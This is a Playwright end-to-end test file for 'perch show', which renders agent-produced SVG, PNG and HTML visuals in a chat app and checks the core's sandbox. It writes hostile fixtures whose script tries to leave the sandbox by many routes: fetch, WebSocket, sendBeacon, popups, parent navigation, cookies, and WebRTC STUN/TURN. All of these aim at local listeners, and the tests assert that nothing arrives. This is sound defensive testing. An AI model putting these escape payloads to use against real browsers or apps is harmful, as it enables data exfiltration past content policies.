/**
 * Live checks of `perch show`. First, a Claude session (haiku) runs `perch show` on an SVG chart, a PNG and a hostile SVG
 * (a script, a stylesheet import and a picture, all naming a local server) in its Workspace, in one command. The Chat
 * view draws each after the step that ran the command, from the core's copy at `visual?id=` with the sandbox headers,
 * opens one full size, and nothing reaches the local server. One paid turn. Second, with no paid turn (the agent's own
 * shell, Claude Code's `!`), two HTML pages: each is a card in the chat and opens beside it, framed from its own address
 * (`visual/<id>`); a hostile one finds every way out of its frame closed (network, popups, navigation to Perch or
 * elsewhere, storage, its parent) and a second draws with Perch's libraries. Isolated core and daemon, see docs/TESTING.md.
 *
 *   cargo build -p perch-core -p perchd && cd e2e && npx playwright test -c native-composer.config.ts chat-visuals.spec.ts
 */
import { test, expect, type BrowserContext, type Page } from "@playwright/test";
import { execFileSync, spawn, type ChildProcess } from "node:child_process";
import * as dgram from "node:dgram";
import * as fs from "node:fs";
import * as http from "node:http";
import * as net from "node:net";
import * as os from "node:os";
import * as path from "node:path";
import { fixtureRuntimeEnv, cleanupFixtureRuntime } from "./fixtureRuntime";
import { withLocalToken } from "./localAuth";
import { setChatMode } from "./chatMode";
import { addProject, startFromPanel } from "./projects";
import { cheapModelEnv, pinReporterModels, CHEAP_CLAUDE_MODEL } from "./cheapModel";

const root = path.resolve(__dirname, "..");
/** The core's policy for a page (`perch_core::visuals::HTML_CSP`), exactly. */
const HTML_CSP = "sandbox allow-scripts; default-src 'none'; script-src 'unsafe-inline'; style-src 'unsafe-inline'; img-src data: blob:; font-src data:; media-src 'none'; connect-src 'none'; frame-src 'none'; child-src 'none'; worker-src 'none'; object-src 'none'; manifest-src 'none'; form-action 'none'; base-uri 'none'; webrtc 'block'; frame-ancestors 'self'";

async function freePort(): Promise<number> {
  return new Promise((resolve) => {
    const server = net.createServer();
    server.listen(0, "127.0.0.1", () => { const port = (server.address() as net.AddressInfo).port; server.close(() => resolve(port)); });
  });
}

/** Wait for the chat to be ready again, approving a command the agent asks leave to run. */
async function untilReady(ui: ReturnType<Page["getByTestId"]>, timeout: number) {
  const deadline = Date.now() + timeout;
  while (Date.now() < deadline) {
    if ((await ui.getAttribute("data-state").catch(() => "")) === "ready") return;
    const card = ui.getByTestId("native-cli-request");
    if (await card.isVisible().catch(() => false)) await card.getByTestId("native-cli-request-option-1").click().catch(() => {});
    await new Promise((resolve) => setTimeout(resolve, 1000));
  }
  throw new Error("the agent did not become ready");
}

test("an agent's perch show draws its picture in the chat, from the core's sandboxed copy", async ({ page }, testInfo) => {
  test.setTimeout(300_000);
  const fixture = fs.mkdtempSync(path.join(os.tmpdir(), "perch-visuals-"));
  const title = `Visual ${Date.now().toString(36).toUpperCase()}`;
  const [dotTitle, hostileTitle] = [`${title} dot`, `${title} hostile`];
  fs.writeFileSync(path.join(fixture, "chart.svg"), '<svg xmlns="http://www.w3.org/2000/svg" width="240" height="120"><rect width="240" height="120" fill="rgb(20,160,40)"/></svg>');
  fs.writeFileSync(path.join(fixture, "dot.png"), Buffer.from("iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==", "base64"));
  // Everything the hostile SVG names is on this server; a browser drawing it as a picture asks for none of it.
  const asked: string[] = [];
  const watch = http.createServer((request, response) => { asked.push(request.url ?? ""); response.end(); });
  await new Promise<void>((resolve) => watch.listen(0, "127.0.0.1", resolve));
  const at = `http://127.0.0.1:${(watch.address() as net.AddressInfo).port}`;
  fs.writeFileSync(path.join(fixture, "hostile.svg"), `<svg xmlns="http://www.w3.org/2000/svg" width="120" height="60"><script>fetch("${at}/script")</script><style>@import url(${at}/style.css);</style><image href="${at}/image.png" width="120" height="60"/><rect width="60" height="60" fill="rgb(200,40,40)"/></svg>`);
  const port = await freePort();
  let core: ChildProcess | undefined;
  let log: number | undefined;
  const ui = page.getByTestId("native-cli-chat");
  const cli = page.getByTestId("persistent-agent-terminal");
  const box = ui.getByTestId("native-cli-composer");
  const served: Array<{ status: number; csp: string; nosniff: string }> = [];
  page.on("response", (response) => {
    if (response.url().includes("/visual?id=")) served.push({ status: response.status(), csp: response.headers()["content-security-policy"] ?? "", nosniff: response.headers()["x-content-type-options"] ?? "" });
  });
  try {
    fs.writeFileSync(path.join(fixture, "hosts.json"), '{"hosts":[]}');
    fs.writeFileSync(path.join(fixture, "providers.json"), '{"version":1,"providers":[]}');
    pinReporterModels(fixture);
    log = fs.openSync(path.join(fixture, "core.log"), "a");
    core = spawn(path.join(root, "target/debug/perch-core"), ["--port", String(port), "--db-path", path.join(fixture, "history.sqlite"), "--hosts-path", path.join(fixture, "hosts.json"), "--providers-path", path.join(fixture, "providers.json")], {
      cwd: root,
      env: { ...process.env, ...fixtureRuntimeEnv(fixture), PERCH_NO_LOGIN_PATH: "1", ...cheapModelEnv("claude", fixture) },
      stdio: ["ignore", log, log],
    });
    const url = `http://127.0.0.1:${port}`;
    await expect.poll(async () => { if (core!.exitCode !== null) throw new Error("Core exited"); try { return (await fetch(url)).ok; } catch { return false; } }, { timeout: 20_000 }).toBe(true);
    await page.context().addInitScript((directory) => {
      if (location.protocol !== "http:" || window !== window.top) return;
      localStorage.setItem("perch.onboarding.seen", "1");
      localStorage.setItem("perch.dirBrowser.lastPath.local", directory);
    }, fixture);
    await page.goto(url, { waitUntil: "networkidle" });
    await addProject(page, fixture);
    await startFromPanel(page, { agent: "claude", where: path.basename(fixture) });
    await expect(cli).toHaveAttribute("data-terminal-id", /.+/, { timeout: 30_000 });
    await expect(cli.locator(".xterm-rows")).toContainText(/Claude Code/, { timeout: 30_000 });
    await setChatMode(page, "ui");
    await expect(ui).toHaveAttribute("data-native-pid", /\d+/, { timeout: 25_000 });
    await expect(box).toBeEnabled();
    // Fail before the paid turn if the cheap-model pin did not take.
    await expect(ui.locator(".native-cli-chat__model")).toHaveAttribute("data-model", CHEAP_CLAUDE_MODEL);

    await box.fill(`Run exactly this one shell command, with no other tools: perch show chart.svg --title "${title}" && perch show dot.png --title "${dotTitle}" && perch show hostile.svg --title "${hostileTitle}"   Then reply with its output and nothing else.`);
    await ui.getByRole("button", { name: "Send", exact: true }).click();
    await expect(box).toHaveValue("", { timeout: 15_000 });
    await untilReady(ui, 180_000);
    const reply = await ui.locator('[data-native-role="assistant"]').last().innerText();
    await testInfo.attach("reply", { body: reply, contentType: "text/plain" });
    expect(reply).toContain(`Shown in the chat as "${title}"`);

    // Each drawn once, in order, after the run that showed them, from the core's copy with the sandbox headers.
    const rows = ui.getByTestId("chat-visual");
    await expect(rows).toHaveCount(3, { timeout: 15_000 });
    const row = rows.nth(0);
    await expect(row).toContainText(title);
    await expect(rows.nth(1)).toContainText(dotTitle);
    await expect(rows.nth(2)).toContainText(hostileTitle);
    const image = row.getByRole("img", { name: title });
    await expect(image).toHaveAttribute("src", /\/visual\?id=/);
    const natural = (name: string) => ui.getByRole("img", { name, exact: true }).evaluate((element: HTMLImageElement) => element.complete && element.naturalWidth);
    for (const [name, width] of [[title, 240], [dotTitle, 1], [hostileTitle, 120]] as const) {
      await expect.poll(() => natural(name), { timeout: 15_000, message: name }).toBe(width);
    }
    await page.waitForTimeout(1000);
    expect(asked, "the hostile SVG's script, stylesheet and picture are never fetched").toEqual([]);
    expect(served.length).toBeGreaterThan(0);
    for (const answer of served) {
      expect(answer.status).toBe(200);
      expect(answer.csp).toContain("sandbox");
      expect(answer.nosniff).toBe("nosniff");
    }
    const before = await row.evaluate((element) => ({ testid: element.previousElementSibling?.getAttribute("data-testid"), text: element.previousElementSibling?.textContent ?? "" }));
    expect(before.testid, "drawn right after the run that showed it").toBe("native-cli-run");
    expect(before.text, "the run that ran perch show").toContain("perch show");
    await page.screenshot({ path: testInfo.outputPath("chat-visual.png") });

    // A press opens it full size; Escape closes it.
    await row.getByTestId("chat-visual-open").click();
    const dialog = page.getByRole("dialog", { name: `Preview of ${title}` });
    await expect(dialog.getByRole("img", { name: title })).toBeVisible();
    await page.keyboard.press("Escape");
    await expect(dialog).toHaveCount(0);
    // The copy is the core's: the source file changing later changes nothing shown.
    expect(execFileSync("sqlite3", ["-readonly", path.join(fixture, "history.sqlite"), "select count(*) from chat_visuals"], { encoding: "utf8" }).trim()).toBe("3");
  } catch (error) {
    await setChatMode(page, "cli").catch(() => {});
    await testInfo.attach("terminal", { body: await cli.locator(".xterm-rows").innerText({ timeout: 8_000 }).catch(() => "unavailable"), contentType: "text/plain" });
    await testInfo.attach("visible-state", { body: await page.locator("body").innerText().catch(() => "unavailable"), contentType: "text/plain" });
    throw error;
  } finally {
    if (core && core.exitCode === null && core.signalCode === null) {
      const child = core;
      await new Promise<void>((resolve) => { child.once("exit", () => resolve()); child.kill("SIGKILL"); });
    }
    await cleanupFixtureRuntime(root, fixture).catch(() => {
      const daemonDir = `--dir ${fs.realpathSync(fixture)}/daemon`;
      for (const line of execFileSync("ps", ["-axo", "pid,command"], { encoding: "utf8" }).split("\n").filter((entry) => entry.includes(daemonDir))) {
        const pid = Number(line.trim().split(/\s+/)[0]);
        try { process.kill(-pid, "SIGTERM"); process.kill(pid, "SIGTERM"); } catch { /* already gone */ }
      }
    });
    watch.close();
    if (log !== undefined) fs.closeSync(log);
    fs.rmSync(fixture, { recursive: true, force: true, maxRetries: 10, retryDelay: 300 });
  }
});

/** Pages an agent shows: one tries every way out of its frame, one draws with Perch's chart, diagram and math libraries. */
// A fresh window's script: it tells its parent it ran, and tries WebRTC with constructors nothing has touched.
const REALM = (stun: string) => `<script>parent.postMessage("realm","*");try{const pc=new RTCPeerConnection({iceServers:[{urls:"stun:${stun}"}]});pc.createDataChannel("x");pc.createOffer().then((o)=>pc.setLocalDescription(o))}catch(e){}</scr` + "ipt>";
const HOSTILE_PAGE = (at: string, stun: string, hint: string) => `<!doctype html><html><head><title>Hostile</title>
<link rel="preconnect" href="${at}"><link rel="dns-prefetch" href="${at}"></head><body><p id="result">running</p>
<iframe srcdoc="${REALM(stun).replace(/"/g, "&quot;")}"></iframe>
<div><template shadowrootmode="closed"><iframe srcdoc="${REALM(stun).replace(/"/g, "&quot;")}"></iframe></template></div>
<img src="${at}/static-img"><form id="f" action="${at}/form" method="post"><input name="a" value="1"></form><a id="l" href="${at}/link">go</a>
<script>
const at = "${at}"; let mask = 0; const bit = (n, ok) => { if (ok) mask |= 1 << n; };
try { fetch(at + "/fetch").then(() => bit(0, true), () => {}); } catch (e) {}
try { fetch("/api/sessions").then(() => bit(1, true), () => {}); } catch (e) {}
try { const x = new XMLHttpRequest(); x.open("GET", at + "/xhr"); x.send(); } catch (e) {}
try { new WebSocket(at.replace("http", "ws") + "/ws"); } catch (e) {}
try { const i = new Image(); i.src = at + "/img"; document.body.append(i); } catch (e) {}
try { const s = document.createElement("script"); s.src = at + "/script"; document.head.append(s); } catch (e) {}
try { const f = document.createElement("iframe"); f.src = at + "/frame"; document.body.append(f); } catch (e) {}
try { const l = document.createElement("link"); l.rel = "stylesheet"; l.href = at + "/css"; document.head.append(l); } catch (e) {}
try { navigator.sendBeacon(at + "/beacon", "x"); } catch (e) {}
try { new Worker(URL.createObjectURL(new Blob(["fetch('" + at + "/worker')"]))); } catch (e) {}
try { bit(2, !!window.open(at + "/open")); } catch (e) {}
try { localStorage.setItem("k", "v"); bit(3, localStorage.getItem("k") === "v"); } catch (e) {}
try { document.cookie = "a=b"; bit(4, document.cookie.includes("a=b")); } catch (e) {}
try { bit(5, !!parent.document); } catch (e) {}
try { bit(6, typeof top.document.cookie === "string"); } catch (e) {}
bit(7, self.origin !== "null");
// WebRTC, which no frame or connect policy governs: in this window, and in a fresh one of the page's own (an iframe
// with nothing loaded shares its origin, with constructors nothing has touched).
const rtc = (R) => { try { const pc = new R({ iceServers: [{ urls: "stun:${stun}" }, { urls: "turn:" + at.slice(7) + "?transport=tcp", username: "u", credential: "c" }] }); pc.createDataChannel("x"); pc.createOffer().then((o) => pc.setLocalDescription(o)).catch(() => {}); return true; } catch (e) { return false; } };
bit(8, typeof RTCPeerConnection === "function" && rtc(RTCPeerConnection));
addEventListener("message", (e) => { if (e.data === "realm") bit(9, true); });
const realm = ${JSON.stringify(REALM(stun)).replace(/</g, "\\u003c")};
try { const f = document.createElement("iframe"); f.srcdoc = realm; document.body.append(f); } catch (e) {}
try { const h = document.createElement("div"); document.body.append(h); const f = document.createElement("iframe"); f.srcdoc = realm; h.attachShadow({ mode: "closed" }).append(f); } catch (e) {}
try { document.write('<iframe srcdoc="' + realm.replace(/"/g, "&quot;") + '"></iframe>'); } catch (e) {}
// A fresh window reached at once, before anything can remove its frame: a sandboxed page's child has an origin of its own.
try { const f = document.createElement("iframe"); document.body.append(f); bit(10, !!f.contentWindow.document); } catch (e) {}
// No blob: address of the page's own, which a relayed page's frame would load.
bit(11, typeof URL.createObjectURL === "function" || typeof (self.webkitURL || URL).createObjectURL === "function");
try { const h = document.createElement("div"); document.body.append(h); h.setHTMLUnsafe('<template shadowroot' + 'mode="open"><iframe srcdoc="' + realm.replace(/"/g, "&quot;") + '"></iframe></template>'); } catch (e) {}
// Connection hints a script makes, which WebKit acts on whatever the page policy says: they go to their own listener.
try { const l = document.createElement("link"); l.rel = "pre" + "connect"; l.href = "${hint}/dynamic"; document.head.append(l); } catch (e) {}
try { const l = document.createElement("link"); l.rel = "dns-" + "prefetch"; l.href = "${hint}"; document.head.append(l); } catch (e) {}
try { document.getElementById("f").submit(); } catch (e) {}
setTimeout(() => { try { top.location = at + "/top"; } catch (e) {} }, 100);
setTimeout(() => { try { parent.location = at + "/parent"; } catch (e) {} }, 150);
setTimeout(() => { try { document.getElementById("l").click(); } catch (e) {} }, 200);
setTimeout(() => { document.getElementById("result").textContent = "done " + mask + " " + self.origin; }, 1500);
</script></body></html>`;

const LIBRARIES_PAGE = `<!doctype html><html><body><canvas id="c" width="200" height="100"></canvas><div id="k"></div><div id="m"></div><p id="result">running</p>
<a id="top" href="#" onclick="document.title = 'sorted'">Sort</a> <a id="near" href="other.html">near</a> <a id="away" href="https://example.invalid/away">away</a> <span id="deep"></span>
<script src="perch:chart.js"></script>
<script src="perch:mermaid.js"></script>
<script src="perch:katex.js"></script>
<script>
// Names a script may use: Perch marks these words to keep them out of markup, and the page's scripts still run.
const shadowRootMode = 1, onPreconnect = 2;
let mask = 0; const errors = [];
document.getElementById("deep").attachShadow({ mode: "open" }).innerHTML = '<a href="https://example.invalid/deep">deep</a>';
try { new Chart(document.getElementById("c"), { type: "bar", data: { labels: ["a"], datasets: [{ data: [1] }] }, options: { animation: false } }); mask |= 1; } catch (e) { errors.push("chart " + e); }
try { katex.render("x^2", document.getElementById("k")); if (document.querySelector("#k .katex")) mask |= 2; } catch (e) { errors.push("katex " + e); }
(async () => {
  try { mermaid.initialize({ startOnLoad: false }); const { svg } = await mermaid.render("g1", "graph TD; A-->B"); document.getElementById("m").innerHTML = svg; if (document.querySelector("#m svg")) mask |= 4; } catch (e) { errors.push("mermaid " + e); }
  document.getElementById("result").textContent = "drawn " + mask + " " + errors.join("; ");
})();
</script></body></html>`;

test("an agent's page opens beside its chat in a frame that reaches nothing, with no paid turn", async ({ page, context, browserName }, testInfo) => {
  test.setTimeout(240_000);
  const fixture = fs.mkdtempSync(path.join(os.tmpdir(), "perch-pages-"));
  const title = `Page ${Date.now().toString(36).toUpperCase()}`;
  const [hostileTitle, librariesTitle] = [`${title} hostile`, `${title} libraries`];
  // Everything the hostile page tries is on this server; none of it may arrive.
  const asked: string[] = [];
  const watch = http.createServer((request, response) => { asked.push(`${request.method} ${request.url}`); response.end("ok"); });
  watch.on("upgrade", (request, socket) => { asked.push(`UPGRADE ${request.url}`); socket.destroy(); });
  // Every connection, one that sends nothing (a preconnect) or no HTTP (TURN over TCP) included.
  let connections = 0;
  watch.on("connection", () => { connections++; });
  await new Promise<void>((resolve) => watch.listen(0, "127.0.0.1", resolve));
  const at = `http://127.0.0.1:${(watch.address() as net.AddressInfo).port}`;
  // A STUN listener: any packet is WebRTC reaching the network.
  const stunned: string[] = [];
  const stunServer = dgram.createSocket("udp4");
  stunServer.on("message", (message, from) => stunned.push(`${from.address}:${from.port} ${message.length}B`));
  await new Promise<void>((resolve) => stunServer.bind(0, "127.0.0.1", resolve));
  const stun = `127.0.0.1:${stunServer.address().port}`;
  let hinted = 0;
  const hintServer = http.createServer((request, response) => { asked.push(`HINT ${request.method} ${request.url}`); response.end(); });
  hintServer.on("connection", () => { hinted++; });
  await new Promise<void>((resolve) => hintServer.listen(0, "127.0.0.1", resolve));
  const hint = `http://127.0.0.1:${(hintServer.address() as net.AddressInfo).port}`;
  fs.writeFileSync(path.join(fixture, "hostile.html"), HOSTILE_PAGE(at, stun, hint));
  fs.writeFileSync(path.join(fixture, "libraries.html"), LIBRARIES_PAGE);
  const port = await freePort();
  let core: ChildProcess | undefined;
  let log: number | undefined;
  const ui = page.getByTestId("native-cli-chat");
  const cli = page.getByTestId("persistent-agent-terminal");
  const pages: string[] = [];
  context.on("page", (opened) => pages.push(opened.url()));
  const consoled: string[] = [];
  page.on("console", (message) => consoled.push(`${message.type()}: ${message.text()}`));
  page.on("pageerror", (error) => consoled.push(`pageerror: ${error.message}`));
  // Every answer of the core's visual routes (a page's own address `visual/<id>`, or `visual?id=`).
  const served: Array<{ url: string; type: string; csp: string[] }> = [];
  page.on("response", async (response) => {
    if (!/\/visual[/?]/.test(new URL(response.url()).pathname + new URL(response.url()).search)) return;
    const headers = await response.headersArray();
    served.push({ url: response.url(), type: response.headers()["content-type"] ?? "", csp: headers.filter((h) => h.name.toLowerCase() === "content-security-policy").map((h) => h.value) });
  });
  try {
    fs.writeFileSync(path.join(fixture, "hosts.json"), '{"hosts":[]}');
    fs.writeFileSync(path.join(fixture, "providers.json"), '{"version":1,"providers":[]}');
    pinReporterModels(fixture);
    log = fs.openSync(path.join(fixture, "core.log"), "a");
    core = spawn(path.join(root, "target/debug/perch-core"), ["--port", String(port), "--db-path", path.join(fixture, "history.sqlite"), "--hosts-path", path.join(fixture, "hosts.json"), "--providers-path", path.join(fixture, "providers.json")], {
      cwd: root,
      env: { ...process.env, ...fixtureRuntimeEnv(fixture), PERCH_NO_LOGIN_PATH: "1", ...cheapModelEnv("claude", fixture) },
      stdio: ["ignore", log, log],
    });
    const url = `http://127.0.0.1:${port}`;
    await expect.poll(async () => { if (core!.exitCode !== null) throw new Error("Core exited"); try { return (await fetch(url)).ok; } catch { return false; } }, { timeout: 20_000 }).toBe(true);
    await page.context().addInitScript((directory) => {
      if (location.protocol !== "http:" || window !== window.top) return;
      localStorage.setItem("perch.onboarding.seen", "1");
      localStorage.setItem("perch.dirBrowser.lastPath.local", directory);
    }, fixture);
    await page.goto(url, { waitUntil: "networkidle" });
    const app = page.url();
    await addProject(page, fixture);
    await startFromPanel(page, { agent: "claude", where: path.basename(fixture) });
    await expect(cli).toHaveAttribute("data-terminal-id", /.+/, { timeout: 30_000 });
    await expect(cli.locator(".xterm-rows")).toContainText(/Claude Code/, { timeout: 30_000 });
    // The agent's own shell runs perch show (Claude Code's bash mode, `!`): no model turn.
    const input = cli.locator(".xterm-helper-textarea");
    // Never a prompt: once the CLI is ready, stop here unless `!` put it in shell mode.
    await expect(cli.locator(".xterm-rows")).toContainText("shift+tab to cycle", { timeout: 30_000 });
    await input.press("!");
    await expect(cli.locator(".xterm-rows")).toContainText("! for shell mode", { timeout: 5_000 });
    await input.pressSequentially(`perch show hostile.html --title "${hostileTitle}" && perch show libraries.html --title "${librariesTitle}"`, { delay: 5 });
    await input.press("Enter");
    await expect(cli.locator(".xterm-rows")).toContainText(`Shown in the chat as "${librariesTitle}"`, { timeout: 30_000 });
    await setChatMode(page, "ui");
    await expect(ui).toHaveAttribute("data-native-pid", /\d+/, { timeout: 25_000 });
    await expect(ui.locator(".native-cli-chat__model")).toHaveAttribute("data-model", CHEAP_CLAUDE_MODEL);

    // In the chat, each is a card: nothing of the page runs there.
    const cards = ui.locator('[data-testid="chat-visual"][data-kind="html"]');
    await expect(cards).toHaveCount(2, { timeout: 15_000 });
    expect(await ui.locator("iframe").count()).toBe(0);

    // Open shows it beside the chat; the page runs and finds every way out closed.
    await cards.filter({ hasText: hostileTitle }).getByTestId("chat-visual-page-open").click();
    const pane = page.getByTestId("split-pane-visual");
    await expect(pane).toHaveCount(1);
    const outer = pane.getByTestId("chat-visual-frame");
    await expect(outer).toHaveAttribute("srcdoc", /sandbox="allow-scripts"/);
    const hostile = page.frameLocator('[data-testid="split-pane-visual"] [data-testid="chat-visual-frame"]').frameLocator("iframe");
    await expect(hostile.locator("#result")).toHaveText("done 0 null", { timeout: 15_000 });
    await page.waitForTimeout(1500);
    expect(asked, "nothing the page tried reached the server").toEqual([]);
    expect(connections, "no connection at all, a preconnect or TURN over TCP included").toBe(0);
    expect(stunned, "no STUN packet").toEqual([]);
    // A connection hint a script makes: WebKit opens a connection for it (its preconnect asks no page policy), with
    // nothing sent on it; Chromium opens none. The page's own markup names none (the core unspells it).
    if (testInfo.project.name === "webkit") {
      if (hinted) testInfo.annotations.push({ type: "known leak", description: `WebKit preconnect from a script: ${hinted} connection(s), no request` });
      expect(hinted).toBeLessThanOrEqual(1);
    } else expect(hinted, "no connection for a connection hint").toBe(0);
    // Going to another of Perch's pages itself (the core's route, another id): refused before any request, and the
    // frame is retired.
    const own = page.frames().find((frame) => frame.url().includes("/visual/"));
    expect(own, "the page's own frame").toBeTruthy();
    const servedBefore = served.length;
    await own!.evaluate((to) => { location.href = to; }, `${new URL(app).origin}/visual?id=other`).catch(() => {});
    await expect(pane.getByTestId("chat-visual-retired")).toBeVisible({ timeout: 10_000 });
    await page.waitForTimeout(1000);
    expect(served.slice(servedBefore), "its navigation reached nothing of Perch's").toEqual([]);
    expect(asked, "nor anything else").toEqual([]);
    expect(page.url(), "the app was not navigated").toBe(app);
    expect(pages, "no window was opened").toEqual([]);
    await expect(ui).toBeVisible();
    await page.screenshot({ path: testInfo.outputPath("chat-visual-page.png") });

    // Perch's libraries draw under the same policy.
    await cards.filter({ hasText: librariesTitle }).getByTestId("chat-visual-page-open").click();
    await expect(pane).toHaveCount(2);
    const libraries = page.frameLocator('[data-testid="split-pane-visual"] >> nth=1 >> [data-testid="chat-visual-frame"]').frameLocator("iframe");
    await expect(libraries.locator("#result")).toHaveText(/^drawn 7 /, { timeout: 30_000 });
    await expect(libraries.locator("#k .katex")).toHaveCount(1);
    await expect(libraries.locator("#m svg")).toHaveCount(1);
    // Pressing a link to the page itself (`#`, a script's button) or a relative one opens nothing, and the page stays.
    const browserTabs = page.getByTestId("browser-tab");
    await libraries.locator("#top").click();
    await libraries.locator("#near").click();
    await page.waitForTimeout(1000);
    await expect(browserTabs, "no tab was opened for the page's own links").toHaveCount(0);
    expect(pages).toEqual([]);
    await expect(libraries.locator("#result")).toHaveText(/^drawn 7 /);
    // A pressed web link opens in a browser tab beside it (the press is seen through both frames).
    await libraries.locator("#away").click();
    await expect(browserTabs).toHaveCount(1, { timeout: 5_000 });
    await expect(browserTabs).toHaveAttribute("title", "https://example.invalid/away");
    await page.getByTestId("browser-tab-close").click();
    await expect(browserTabs).toHaveCount(0);
    // A link in the page's own shadow root too.
    await libraries.getByText("deep").click();
    await expect(browserTabs).toHaveCount(1, { timeout: 5_000 });
    await expect(browserTabs).toHaveAttribute("title", "https://example.invalid/deep");
    await page.getByTestId("browser-tab-close").click();
    await expect(browserTabs).toHaveCount(0);
    await expect(libraries.locator("#result")).toHaveText(/^drawn 7 /);
    // The app's theme turns the other way: the page's frame takes the new scheme, and the page is not reloaded. WebKit
    // (the phone's engine) gives it to the page's `prefers-color-scheme`; Chromium gives a frame the browser's own.
    const drawn = page.frames().filter((frame) => frame.url().includes("/visual/")).at(-1)!;
    const light = () => drawn.evaluate(() => matchMedia("(prefers-color-scheme: light)").matches);
    const wasLight = await light();
    const scheme = wasLight ? "dark" : "light";
    await page.evaluate((to) => document.documentElement.style.setProperty("color-scheme", to), scheme);
    await expect(page.frameLocator('[data-testid="split-pane-visual"] >> nth=1 >> [data-testid="chat-visual-frame"]').locator("iframe")).toHaveCSS("color-scheme", scheme);
    if (browserName === "webkit") await expect.poll(light, { timeout: 5_000 }).toBe(!wasLight);
    else testInfo.annotations.push({ type: "known gap", description: "Chromium gives a page's frame the browser's colour scheme, not the app's" });
    await expect(libraries.locator("#result")).toHaveText(/^drawn 7 /);
    // And going off the computer itself: refused before any request, and retired.
    const second = page.frames().filter((frame) => frame.url().includes("/visual/")).at(-1);
    await second!.evaluate((to) => { location.href = to; }, `${at}/nav`).catch(() => {});
    await expect(page.getByTestId("split-pane-visual").nth(1).getByTestId("chat-visual-retired")).toBeVisible({ timeout: 10_000 });
    await page.waitForTimeout(1000);

    // Each page came from the core under its one policy.
    const pagesServed = served.filter((answer) => answer.type.startsWith("text/html"));
    expect(pagesServed.length).toBeGreaterThan(1);
    for (const answer of pagesServed) expect(answer.csp).toEqual([HTML_CSP]);
    expect(asked).toEqual([]);
    expect(connections).toBe(0);
    expect(stunned).toEqual([]);
    // The listeners would hear WebRTC: the same calls from Perch's own page, which no page policy holds, reach them.
    await page.evaluate((server) => {
      const pc = new RTCPeerConnection({ iceServers: [{ urls: `stun:${server}` }] });
      pc.createDataChannel("x");
      return pc.createOffer().then((offer) => pc.setLocalDescription(offer));
    }, stun);
    await expect.poll(() => stunned.length, { timeout: 10_000, message: "a STUN request from an unguarded page" }).toBeGreaterThan(0);
  } catch (error) {
    await setChatMode(page, "cli").catch(() => {});
    await testInfo.attach("terminal", { body: await cli.locator(".xterm-rows").innerText({ timeout: 8_000 }).catch(() => "unavailable"), contentType: "text/plain" });
    await testInfo.attach("visible-state", { body: await page.locator("body").innerText().catch(() => "unavailable"), contentType: "text/plain" });
    await testInfo.attach("console", { body: consoled.join("\n"), contentType: "text/plain" });
    throw error;
  } finally {
    if (core && core.exitCode === null && core.signalCode === null) {
      const child = core;
      await new Promise<void>((resolve) => { child.once("exit", () => resolve()); child.kill("SIGKILL"); });
    }
    await cleanupFixtureRuntime(root, fixture).catch(() => {
      const daemonDir = `--dir ${fs.realpathSync(fixture)}/daemon`;
      for (const line of execFileSync("ps", ["-axo", "pid,command"], { encoding: "utf8" }).split("\n").filter((entry) => entry.includes(daemonDir))) {
        const pid = Number(line.trim().split(/\s+/)[0]);
        try { process.kill(-pid, "SIGTERM"); process.kill(pid, "SIGTERM"); } catch { /* already gone */ }
      }
    });
    watch.close();
    stunServer.close();
    hintServer.close();
    if (log !== undefined) fs.closeSync(log);
    fs.rmSync(fixture, { recursive: true, force: true, maxRetries: 10, retryDelay: 300 });
  }
});

// Through the relay a phone gets a page as a copy (a blob: no headers, so none of the core's policy), and an agent
// can open any visual with no press (`perch mod do visual.open`). The core answers the page route only for a page,
// and the phone frames a copy only if it starts as one the core built: a picture with a script, opened as a page,
// shows the missing note and runs nothing. A page opened the same way is framed, so the note is the picture's.
test("a picture an agent opens as a page through the relay runs nothing, with no paid turn", async ({ page, browser }) => {
  test.setTimeout(300_000);
  const fixture = fs.mkdtempSync(path.join(os.tmpdir(), "perch-relay-pages-"));
  const stamp = Date.now().toString(36).toUpperCase();
  const [pictureTitle, pageTitle] = [`Picture ${stamp}`, `Relayed ${stamp}`];
  const asked: string[] = [];
  let connections = 0;
  const watch = http.createServer((request, response) => { asked.push(`${request.method} ${request.url}`); response.end("ok"); });
  watch.on("connection", () => { connections++; });
  await new Promise<void>((resolve) => watch.listen(0, "127.0.0.1", resolve));
  const at = `http://127.0.0.1:${(watch.address() as net.AddressInfo).port}`;
  fs.writeFileSync(path.join(fixture, "evil.svg"), `<svg xmlns="http://www.w3.org/2000/svg" width="120" height="60"><script>fetch("${at}/script");new Image().src="${at}/img";setTimeout(()=>{location.href="${at}/nav"},300)</script><image href="${at}/image.png" width="120" height="60"/><rect width="60" height="60" fill="rgb(200,40,40)"/></svg>`);
  fs.writeFileSync(path.join(fixture, "fine.html"), '<!doctype html><p id="ok">waiting</p><script>const onPreconnect = "é"; document.getElementById("ok").textContent = "relayed";</scr' + 'ipt>');
  const [port, relayPort] = [await freePort(), await freePort()];
  const relayOrigin = `http://127.0.0.1:${relayPort}`;
  let core: ChildProcess | undefined;
  let relay: ChildProcess | undefined;
  let log: number | undefined;
  let socket: WebSocket | undefined;
  let phoneContext: BrowserContext | undefined;
  const cli = page.getByTestId("persistent-agent-terminal");
  try {
    fs.writeFileSync(path.join(fixture, "hosts.json"), '{"hosts":[]}');
    fs.writeFileSync(path.join(fixture, "providers.json"), '{"version":1,"providers":[]}');
    pinReporterModels(fixture);
    log = fs.openSync(path.join(fixture, "core.log"), "a");
    // The relay Worker as `wrangler dev` runs it (cd relay && npm install), in a group of its own to stop as one.
    relay = spawn("npx", ["wrangler", "dev", "--ip", "127.0.0.1", "--port", String(relayPort), "--persist-to", path.join(fixture, "wrangler")], { cwd: path.join(root, "relay"), stdio: ["ignore", log, log], detached: true });
    core = spawn(path.join(root, "target/debug/perch-core"), ["--port", String(port), "--db-path", path.join(fixture, "history.sqlite"), "--hosts-path", path.join(fixture, "hosts.json"), "--providers-path", path.join(fixture, "providers.json")], {
      cwd: root,
      env: { ...process.env, ...fixtureRuntimeEnv(fixture), PERCH_NO_LOGIN_PATH: "1", PERCH_DEVICES: path.join(fixture, "devices.json"), PERCH_DEFAULT_RELAY: relayOrigin, ...cheapModelEnv("claude", fixture) },
      stdio: ["ignore", log, log],
    });
    const url = `http://127.0.0.1:${port}`;
    const up = (to: string) => async () => { try { return (await fetch(to, { signal: AbortSignal.timeout(500) })).ok; } catch { return false; } };
    await expect.poll(up(url), { timeout: 20_000, message: "the core" }).toBe(true);
